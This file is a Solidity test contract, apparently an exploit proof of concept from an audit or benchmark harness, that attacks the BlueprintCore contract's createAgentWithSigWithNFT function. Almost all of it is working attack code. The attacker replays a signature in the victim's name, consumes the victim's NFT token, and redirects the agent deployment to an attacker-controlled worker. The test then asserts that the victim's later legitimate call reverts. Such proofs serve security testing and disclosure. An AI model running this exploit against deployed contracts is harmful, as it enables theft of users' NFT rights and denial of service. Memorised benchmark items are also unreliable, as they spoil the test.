// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L08_r1 is ExhibitHarness {
    address victim;
    address attacker;
    address attackerWorker;
    address legitWorker;
    MockERC721 nft;

    function _setup() internal {
        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);
        attackerWorker = address(0xCAFE);
        legitWorker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);
    }

    function _sigFor(bytes32 pid, string memory prop, string memory url) internal view returns (bytes memory) {
        (bytes memory sig,) = generateSignature(pid, prop, url);
        return sig;
    }

    function exploit() internal override {
        _setup();
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _attacker(attacker);
        _victim(victim);

        bytes32 P1 = keccak256("P1");
        bytes32 P2 = keccak256("P2");
        bytes32 P3 = keccak256("P3");
        string memory prop1 = "proposal1";
        string memory prop2 = "proposal2";
        string memory prop3 = "proposal3";
        string memory url = "app.crestal.network";

        // BEFORE probe: victim legitimately creates agent with tokenId 1
        bytes memory sig1 = _sigFor(P1, prop1, url);
        bytes memory data1 = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector, P1, prop1, legitWorker, url, sig1, uint256(1)
        );
        vm.prank(victim);
        bool okBefore = _probe("createAgentWithSigWithNFT", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // ATTACK: attacker reuses victim's signature for P2 but substitutes attackerWorker + tokenId 2
        bytes memory sig2 = _sigFor(P2, prop2, url);
        bytes memory data2 = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector, P2, prop2, attackerWorker, url, sig2, uint256(2)
        );
        vm.prank(attacker);
        (bool okAttack,) = address(blueprint).call(data2);
        assertTrue(okAttack, "attack failed");

        // Harmful outcome: victim's NFT tokenId 2 consumed, deployment assigned to attacker's worker
        assertEq(uint256(blueprint.nftTokenIdMap(2)), uint256(BlueprintCore.Status.Pickup), "nft not consumed");
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(victim);
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status not pickup");
        assertEq(worker, attackerWorker, "worker not attacker");

        // AFTER probe: victim's fresh legitimate call with tokenId 2 reverts (DoS)
        bytes memory sig3 = _sigFor(P3, prop3, url);
        bytes memory data3 = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector, P3, prop3, legitWorker, url, sig3, uint256(2)
        );
        vm.prank(victim);
        bool okAfter = _probe("createAgentWithSigWithNFT", address(blueprint), data3);
        assertFalse(okAfter, "after probe should revert");
    }
}
